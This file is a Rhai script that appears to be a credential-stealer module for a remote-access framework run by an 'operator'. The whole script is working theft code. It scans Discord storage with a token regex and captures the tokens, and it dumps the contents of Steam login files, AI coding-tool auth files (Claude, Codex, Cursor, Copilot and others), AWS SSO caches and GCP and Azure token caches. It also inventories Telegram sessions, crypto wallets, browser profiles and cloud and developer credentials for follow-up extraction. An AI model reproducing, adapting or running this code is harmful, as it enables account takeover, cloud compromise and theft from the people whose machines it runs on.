// cred_sweep.rhai - aggregate credential sweep (all collectors, merged).
//
// BLUF: one pass over every credential source RCM covers, existing and
// new, merged into a single JSON document. High-value small files
// (Discord tokens, SSO caches, AI-tool auth files, vdf config) are
// captured inline; bulky stores (browser cookies, tdata, wallet trees)
// are inventoried with presence and size, and the dedicated collector
// script for each source is named in "detail" so the operator can task
// the full extraction as a follow-up.
//
// Merge map (detail scripts):
// files / chrome / firefox -> cred_dump, cred_chrome, cred_firefox
// discord -> cred_discord (tokens captured here too)
// telegram -> cred_telegram
// steam -> cred_steam
// ai_tools -> cred_aitools
// cloud -> cred_cloudtokens
// wallets -> cred_wallets
// browsers_extra -> cred_browsers_extra
//
// Text captures are capped at 32 KiB per file, token scans at 256 KiB
// per file and 200 files per tree. Missing paths are reported as absent,
// never as errors.
//
// Usage:
// cred_sweep -> resolve the home directory from the environment
// cred_sweep <home> -> explicit home directory (tests, mounted images)
//
// Output: one JSON document on stdout (lands in the Jobs panel / history).

let token_re = "(mfa\\.[\\w-]{84}|[MN][A-Za-z0-9]{23}\\.[\\w-]{6}\\.[\\w-]{27})";
let max_text_bytes = 32768;    // 32 KiB per captured text file
let max_scan_bytes = 262144;   // token scan per file
let max_scan_files = 200;      // token scan per tree
let max_depth = 4;

fn esc(s) {
    // String.replace mutates in place and returns () in this rhai build.
    s.replace("\\", "\\\\");
    s.replace("\"", "\\\"");
    s.replace("\n", "\\n");
    s.replace("\r", "\\r");
    s.replace("\t", "\\t");
    return s;
}

fn env_or(name, fallback) {
    let v = internal_env(name);
    if v == "Not Found" || v == "" { return fallback; }
    return v;
}

fn present(s) {
    return !s.starts_with("Error:") && s != "";
}

// Directory listing as a Rhai array of [name, is_dir, size]. Empty on error.
fn ls_entries(dir) {
    let out = [];
    let listing = internal_ls(dir);
    if listing.starts_with("Error") { return out; }
    if internal_json_get(listing, "error") != "null" { return out; }
    let i = 0;
    loop {
        let name = internal_json_get(listing, i + ".name");
        if name == "null" { break; }
        let is_dir = internal_json_get(listing, i + ".is_dir") == "true";
        let size = parse_int(internal_json_get(listing, i + ".size"));
        out.push([name, is_dir, size]);
        i += 1;
        if i >= 2000 { break; }
    }
    return out;
}

fn valid_token(t) {
    if t.starts_with("mfa.") { return t.len() == 88; }
    return t.len() == 59;
}

fn json_str_array(arr) {
    let out = "[";
    for t in arr {
        if out != "[" { out += ","; }
        out += "\"" + esc(t) + "\"";
    }
    return out + "]";
}

// Capped text capture of one file; absent when the file is missing.
fn text_entry(path, cap) {
    let size = parse_int(internal_file_size(path));
    if size < 0 { return "{\"path\":\"" + esc(path) + "\",\"present\":false}"; }
    let content = internal_read(path);
    if content.starts_with("Error:") {
        return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size + ",\"readable\":false}";
    }
    let trunc = content.len() > cap;
    if trunc { content = content.sub_string(0, cap); }
    return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size +
            ",\"truncated\":" + trunc + ",\"content\":\"" + esc(content) + "\"}";
}

// Presence + size only.
fn stat_entry(path) {
    let size = parse_int(internal_file_size(path));
    if size < 0 { return "{\"path\":\"" + esc(path) + "\",\"present\":false}"; }
    return "{\"path\":\"" + esc(path) + "\",\"present\":true,\"size\":" + size + "}";
}

// ── Platform layout ────────────────────────────────────────────────────
let is_windows = internal_env("OS") == "Windows_NT";
let is_mac = !is_windows && internal_exists("/System/Library/CoreServices") == "true";
let sep = if is_windows { "\\" } else { "/" };
let platform = if is_windows { "windows" } else if is_mac { "macos" } else { "linux" };

let home = if args.len() > 0 { args[0] } else {
    env_or(if is_windows { "USERPROFILE" } else { "HOME" }, "")
};
if home == "" { return "cred_sweep: could not determine a home directory"; }

let roaming = if is_windows { env_or("APPDATA", home + sep + "AppData" + sep + "Roaming") }
    else if is_mac { home + sep + "Library" + sep + "Application Support" }
    else { env_or("XDG_CONFIG_HOME", home + sep + ".config") };
let local = if is_windows { env_or("LOCALAPPDATA", home + sep + "AppData" + sep + "Local") }
    else if is_mac { roaming }
    else { home + sep + ".local" + sep + "share" };

let sysinfo  = internal_sysinfo_json();
let hostname = internal_json_get(sysinfo, "hostname");

print_log("cred_sweep: aggregate sweep (" + platform + ")");

// ── 1. Native sweep + well-known files (presence only; cred_dump has
// the full content path) ─────────────────────────────────────────
let sweep = internal_credential_sweep();
let simple = [
    ["aws_credentials", internal_json_get(internal_aws_credentials(), "credentials")],
    ["vault_token",     internal_vault_token()],
    ["kube_config",     internal_kube_config()],
    ["docker_config",   internal_docker_config()],
    ["git_credentials", internal_git_credentials()],
    ["npm_token",       internal_npm_token()],
];
let files = "[";
for entry in simple {
    if files != "[" { files += ","; }
    files += "{\"name\":\"" + entry[0] + "\",\"present\":" + present(entry[1]) + "}";
}
files += "]";

// ── 2. Discord (full token scan - cheap and high value) ───────────────
let discord_names = if is_windows {
    ["Discord", "discordcanary", "discordptb", "discorddevelopment"]
} else {
    ["discord", "discordcanary", "discordptb", "discorddevelopment"]
};
let discord_tokens = [];
let discord_present = 0;
for name in discord_names {
    let base = roaming + sep + name;
    if internal_exists(base) != "true" { continue; }
    discord_present += 1;
    // Bounded token scan (top level on purpose - fn bodies have a lower
    // expression-depth budget under the engine limits).
    let stack = [[base, 0]];
    let scanned = 0;
    while stack.len() > 0 {
        if scanned >= max_scan_files { break; }
        let item = stack.pop();
        let d = item[0];
        let depth = item[1];
        let depth_next = depth + 1;
        for e in ls_entries(d) {
            let ename = e[0];
            let eisdir = e[1];
            let esize = e[2];
            let full = d + sep + ename;
            if eisdir {
                if depth < max_depth { stack.push([full, depth_next]); }
                continue;
            }
            let ln = ename.to_lower();
            let scannable = ln.ends_with(".log") || ln.ends_with(".ldb")
                         || ln.ends_with(".txt") || ln.ends_with(".json");
            if !scannable { continue; }
            if esize <= 0 || esize > max_scan_bytes { continue; }
            scanned += 1;
            let content = internal_read(full);
            if content.starts_with("Error:") { continue; }
            let hits = internal_regex_findall(token_re, content);
            if hits.starts_with("Error") { continue; }
            let i = 0;
            loop {
                let t = internal_json_get(hits, i + "");
                if t == "null" { break; }
                if valid_token(t) && !(t in discord_tokens) { discord_tokens.push(t); }
                i += 1;
            }
        }
    }
}
let discord = "{\"present\":" + (discord_present > 0) + ",\"clients\":" + discord_present +
              ",\"token_count\":" + discord_tokens.len() +
              ",\"tokens\":" + json_str_array(discord_tokens) + ",\"detail\":\"cred_discord\"}";

// ── 3. Telegram ────────────────────────────────────────────────────────
let tg_roots = [];
if is_windows {
    tg_roots.push(roaming + sep + "Telegram Desktop" + sep + "tdata");
    tg_roots.push(roaming + sep + "Telegram Desktop UWP" + sep + "tdata");
} else if is_mac {
    tg_roots.push(roaming + sep + "Telegram Desktop" + sep + "tdata");
} else {
    tg_roots.push(home + sep + ".local" + sep + "share" + sep + "TelegramDesktop" + sep + "tdata");
    tg_roots.push(home + sep + ".var" + sep + "app" + sep + "org.telegram.desktop" + sep + "data" + sep + "TelegramDesktop" + sep + "tdata");
}
let tg_present = false;
let tg_path = "";
for root in tg_roots {
    if internal_exists(root) == "true" { tg_present = true; tg_path = root; break; }
}
let telegram = "{\"present\":" + tg_present;
if tg_present {
    telegram += ",\"path\":\"" + esc(tg_path) + "\",\"entries\":" + ls_entries(tg_path).len();
}
telegram += ",\"detail\":\"cred_telegram\"}";

// ── 4. Steam ───────────────────────────────────────────────────────────
let steam_roots = [];
if is_windows {
    let reg = internal_reg_read("HKCU", "Software\\Valve\\Steam", "SteamPath");
    if !reg.starts_with("Error:") { steam_roots.push(reg); }
} else if is_mac {
    steam_roots.push(roaming + sep + "Steam");
} else {
    steam_roots.push(home + sep + ".steam" + sep + "steam");
    steam_roots.push(home + sep + ".local" + sep + "share" + sep + "Steam");
}
let steam = "{\"present\":false,\"detail\":\"cred_steam\"}";
for root in steam_roots {
    if internal_exists(root) != "true" { continue; }
    let ssfn = 0;
    for e in ls_entries(root) {
        if !e[1] && e[0].to_lower().starts_with("ssfn") { ssfn += 1; }
    }
    steam = "{\"present\":true,\"path\":\"" + esc(root) + "\",\"ssfn_files\":" + ssfn +
            ",\"loginusers_vdf\":" + text_entry(root + sep + "config" + sep + "loginusers.vdf", max_text_bytes) +
            ",\"detail\":\"cred_steam\"}";
    break;
}

// ── 5. AI tools (presence + small auth files inline) ──────────────────
let ai_checks = [
    ["cursor",        roaming + sep + "Cursor" + sep + "User" + sep + "globalStorage" + sep + "storage.json"],
    ["windsurf",      roaming + sep + "Windsurf" + sep + "User" + sep + "globalStorage" + sep + "storage.json"],
    ["copilot_hosts", home + sep + ".copilot" + sep + "hosts.json"],
    ["gemini_env",    home + sep + ".gemini" + sep + ".env"],
    ["codex_auth",    home + sep + ".codex" + sep + "auth.json"],
    ["claude_creds",  home + sep + ".claude" + sep + "credentials.json"],
    ["kiro_token",    home + sep + ".aws" + sep + "sso" + sep + "cache" + sep + "kiro-auth-token.json"],
];
let ai = "[";
let ai_present = 0;
for c in ai_checks {
    let e = text_entry(c[1], max_text_bytes);
    if internal_json_get(e, "present") != "true" { continue; }
    ai_present += 1;
    if ai != "[" { ai += ","; }
    ai += "{\"tool\":\"" + c[0] + "\",\"file\":" + e + "}";
}
ai += "]";
let ai_tools = "{\"present\":" + (ai_present > 0) + ",\"files_captured\":" + ai_present +
               ",\"files\":" + ai + ",\"detail\":\"cred_aitools\"}";

// ── 6. Cloud tokens (AWS SSO cache inline; gcloud/Azure presence) ─────
let sso_dir = home + sep + ".aws" + sep + "sso" + sep + "cache";
let sso = "[";
let sso_n = 0;
for e in ls_entries(sso_dir) {
    if e[1] || sso_n >= 16 { continue; }
    sso_n += 1;
    if sso != "[" { sso += ","; }
    sso += text_entry(sso_dir + sep + e[0], max_text_bytes);
}
sso += "]";
let gcp_adc = roaming + sep + "gcloud" + sep + "application_default_credentials.json";
let az_msal = home + sep + ".azure" + sep + "msal_token_cache.json";
let cloud = "{\"aws_sso_cache_files\":" + sso_n + ",\"aws_sso_cache\":" + sso +
            ",\"gcp_adc\":" + text_entry(gcp_adc, max_text_bytes) +
            ",\"azure_msal_cache\":" + text_entry(az_msal, max_text_bytes) +
            ",\"detail\":\"cred_cloudtokens\"}";

// ── 7. Wallets (presence only) ─────────────────────────────────────────
let wallet_dirs = [];
if is_windows {
    wallet_dirs = [
        ["exodus", roaming + sep + "Exodus"], ["electrum", roaming + sep + "Electrum"],
        ["atomic", roaming + sep + "atomic"], ["bitcoin", roaming + sep + "Bitcoin"],
        ["monero", roaming + sep + "Monero"], ["ledger_live", roaming + sep + "Ledger Live"],
    ];
} else if is_mac {
    wallet_dirs = [
        ["exodus", roaming + sep + "Exodus"], ["electrum", home + sep + ".electrum"],
        ["atomic", roaming + sep + "atomic"], ["bitcoin", roaming + sep + "Bitcoin"],
    ];
} else {
    wallet_dirs = [
        ["exodus", roaming + sep + "Exodus"], ["electrum", home + sep + ".electrum"],
        ["atomic", roaming + sep + "atomic"], ["bitcoin", home + sep + ".bitcoin"],
        ["monero", home + sep + "Monero"],
    ];
}
let wallets = "[";
let wallets_present = 0;
for w in wallet_dirs {
    if internal_exists(w[1]) != "true" { continue; }
    wallets_present += 1;
    if wallets != "[" { wallets += ","; }
    wallets += "{\"wallet\":\"" + w[0] + "\",\"path\":\"" + esc(w[1]) + "\"}";
}
wallets += "]";
let wallets_json = "{\"present\":" + (wallets_present > 0) + ",\"count\":" + wallets_present +
                   ",\"found\":" + wallets + ",\"detail\":\"cred_wallets\"}";

// ── 8. Extra browsers (presence + profile count) ──────────────────────
let browser_roots = [];
if is_windows {
    browser_roots = [
        ["edge", local + sep + "Microsoft" + sep + "Edge" + sep + "User Data"],
        ["brave", local + sep + "BraveSoftware" + sep + "Brave-Browser" + sep + "User Data"],
        ["arc", local + sep + "Arc" + sep + "User Data"],
        ["vivaldi", local + sep + "Vivaldi" + sep + "User Data"],
        ["opera", roaming + sep + "Opera Software" + sep + "Opera Stable"],
        ["opera_gx", local + sep + "Opera Software" + sep + "Opera GX Stable"],
    ];
} else if is_mac {
    browser_roots = [
        ["edge", roaming + sep + "Microsoft Edge"],
        ["brave", roaming + sep + "BraveSoftware" + sep + "Brave-Browser"],
        ["arc", roaming + sep + "Arc" + sep + "User Data"],
        ["vivaldi", roaming + sep + "Vivaldi"],
        ["opera", roaming + sep + "com.operasoftware.Opera"],
    ];
} else {
    browser_roots = [
        ["edge", roaming + sep + "microsoft-edge"],
        ["brave", roaming + sep + "BraveSoftware" + sep + "Brave-Browser"],
        ["vivaldi", roaming + sep + "vivaldi"],
        ["opera", roaming + sep + "opera"],
    ];
}
let bx = "[";
let bx_present = 0;
for b in browser_roots {
    if internal_exists(b[1]) != "true" { continue; }
    bx_present += 1;
    let profiles = 0;
    for e in ls_entries(b[1]) {
        if e[1] && (e[0] == "Default" || e[0].starts_with("Profile ")) { profiles += 1; }
    }
    if bx != "[" { bx += ","; }
    bx += "{\"browser\":\"" + b[0] + "\",\"root\":\"" + esc(b[1]) + "\",\"profiles\":" + profiles + "}";
}
bx += "]";
let browsers_extra = "{\"present\":" + (bx_present > 0) + ",\"count\":" + bx_present +
                     ",\"found\":" + bx + ",\"detail\":\"cred_browsers_extra\"}";

print_log("cred_sweep: done");
return "{\"source\":\"cred_sweep\",\"hostname\":\"" + esc(hostname) +
       "\",\"platform\":\"" + platform + "\",\"home\":\"" + esc(home) +
       "\",\"sweep\":" + sweep +
       ",\"files\":" + files +
       ",\"discord\":" + discord +
       ",\"telegram\":" + telegram +
       ",\"steam\":" + steam +
       ",\"ai_tools\":" + ai_tools +
       ",\"cloud\":" + cloud +
       ",\"wallets\":" + wallets_json +
       ",\"browsers_extra\":" + browsers_extra + "}";
